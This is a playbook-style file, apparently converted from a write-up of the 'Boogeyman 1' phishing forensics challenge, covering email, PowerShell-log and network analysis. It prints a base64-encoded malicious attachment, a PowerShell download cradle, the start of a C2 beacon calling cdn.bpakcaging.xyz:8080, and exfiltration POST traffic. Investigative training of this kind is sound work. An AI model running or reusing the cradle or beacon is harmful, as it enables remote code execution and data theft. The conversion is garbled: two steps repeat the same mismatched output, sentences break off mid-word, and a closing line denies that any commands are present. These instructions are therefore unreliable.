---
id: challenge-boogeyman-1-0fdccb
name: Boogeyman 1
description: A new threat actor emerges from the wild using the name Boogeyman. Are you afraid of the Boogeyman?
category: forensics
triggers: [boogeyman 1, network_forensics, unknown, boogeyman]
tools: [python, file, wireshark, tshark, cyberchef, nslookup]
artifacts: [.zip]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-626509817531
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Boogeyman 1

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-626509817531.json` (`TECH-CC7014C2BE52A84A`)
**Source validation:** `imported`

## When to use

- Boogeyman 1
- network_forensics
- Unknown

## Steps

### 1. [Email Analysis] Look at that headers!

The Boogeyman is here! Julianne, a finance employee working for Quick Logistics LLC, received a follow-up email regarding an unpaid invoice from their business partner, B Packaging Inc. Unbeknownst to her, the attached document was malicious and compromised her workstation. The security team was able to flag the suspicious execution of the attachment, in addition to the phishing reports received from the other finance department employees, making it seem to be a targeted attack on the finance te Documented artifact: ubuntu@tryhackme$ echo # sample command to rebuild the payload, presuming the encoded payload is written in another file, without all line terminators ubuntu@tryhackme$ cat *PAYLOAD FILE* | base64 -d > Invoice.zip

**Expected:** doing in 2 ways ubuntu@tryhackme:~/Desktop/artefacts$ echo "UEsDBBQAAQAIAGiGLVZRFQDJ3gIAACgJAAAUAAAASW52b2ljZV8yMDIzMDEwMy5sbmvuhS6/jU+4 > ClhWAZwY+LBcOUvw6oMIq5WNiZwjlKXvAj+pMMBFROiABqlJBxngGOoWUKX0yBXsXOhYPq3Z+Zls > vZX0xZqtZ/KWnX/QpZXzW44KZz1eqH+hnLgKXPTBsyTSqpqK9QUvYEsltPMSYnL0IqSNwX2TuL9l > oB0QB3owNKK2cltANxR5Nt3pdYwKJ4BqqI4x7D/ze4bWBT1jlR4HW8VEByEyLoc2fw3I0r0bc/8J > v9g1SZPBvshBg0pxI0/89GR2agMP+Lv6smkO/huUEOSRpidp/ft+prkt5v9sHFyS/Q0CTb9njCi2 > terQ9NTeFAOkNAhGxWUPqPwPzB0cS+GBC2JY3LMqlA0K5

### 2. [Email Analysis] Look at that headers! (command 2)

The Boogeyman is here! Julianne, a finance employee working for Quick Logistics LLC, received a follow-up email regarding an unpaid invoice from their business partner, B Packaging Inc. Unbeknownst to her, the attached document was malicious and compromised her workstation. The security team was able to flag the suspicious execution of the attachment, in addition to the phishing reports received from the other finance department employees, making it seem to be a targeted attack on the finance te Documented artifact: ubuntu@tryhackme$ lnkparse *LNK FILE*

**Expected:** doing in 2 ways ubuntu@tryhackme:~/Desktop/artefacts$ echo "UEsDBBQAAQAIAGiGLVZRFQDJ3gIAACgJAAAUAAAASW52b2ljZV8yMDIzMDEwMy5sbmvuhS6/jU+4 > ClhWAZwY+LBcOUvw6oMIq5WNiZwjlKXvAj+pMMBFROiABqlJBxngGOoWUKX0yBXsXOhYPq3Z+Zls > vZX0xZqtZ/KWnX/QpZXzW44KZz1eqH+hnLgKXPTBsyTSqpqK9QUvYEsltPMSYnL0IqSNwX2TuL9l > oB0QB3owNKK2cltANxR5Nt3pdYwKJ4BqqI4x7D/ze4bWBT1jlR4HW8VEByEyLoc2fw3I0r0bc/8J > v9g1SZPBvshBg0pxI0/89GR2agMP+Lv6smkO/huUEOSRpidp/ft+prkt5v9sHFyS/Q0CTb9njCi2 > terQ9NTeFAOkNAhGxWUPqPwPzB0cS+GBC2JY3LMqlA0K5

### 3. [Endpoint Security] Are you sure that’s an invoice?

Based on the initial findings, we discovered how the malicious attachment compromised Julianne's workstation: A PowerShell command was executed. Decoding the payload reveals the starting point of endpoint activities. Investigation Guide With the following discoveries, we should now proceed with analysing the PowerShell logs to uncover the potential impact of the attack: Using the previous findings, we can start our analysis by searching the execution of the initial payload in the PowerShell logs

**Expected:** ubuntu@tryhackme:~/Desktop/artefacts$ file powershell.json powershell.json: JSON data ubuntu@tryhackme:~/Desktop/artefacts$ cat powershell.json | jq -s -c 'sort_by(.Timestamp) | .[] | {"ScriptBlockText"}' {"ScriptBlockText":"iex (new-object net.webclient).downloadstring(' ')"} {"ScriptBlockText":"$s='cdn.bpakcaging.xyz:8080';$i='8cce49b0-b86459bb-27fe2489';$p='http://';$v=Invoke-WebRequest -UseBasicParsing -Uri $p$s/8cce49b0 -Headers @{\"X-38d2-8f49\"=$i};while ($true){$c=(Invoke-WebRequest -Use

### 4. [Network Traffic Analysis] They got us. Call the bank immediately!

Based on the PowerShell logs investigation, we have seen the full impact of the attack: The threat actor was able to read and exfiltrate two potentially sensitive files. The domains and ports used for the network activity were discovered, including the tool used by the threat actor for exfiltration. Investigation Guide Finally, we can complete the investigation by understanding the network traffic caused by the attack: Utilise the domains and ports discovered from the previous task. All commands

**Expected:** using wirehark filter http.request.method == "POST" POST /27fe2489 HTTP/1.1 X-38d2-8f49: 8cce49b0-b86459bb-27fe2489 User-Agent: Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.18362.145 Content-Type: application/x-www-form-urlencoded Host: cdn.bpakcaging.xyz:8080 Content-Length: 229 Connection: Keep-Alive 13 13 10 13 10 80 97 116 104 32 32 32 32 32 32 32 32 32 32 32 32 32 32 32 13 10 45 45 45 45 32 32 32 32 32 32 32 32 32 32 32 32 32 32 32 13 10 67 58 92 87 105 110 100 111

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
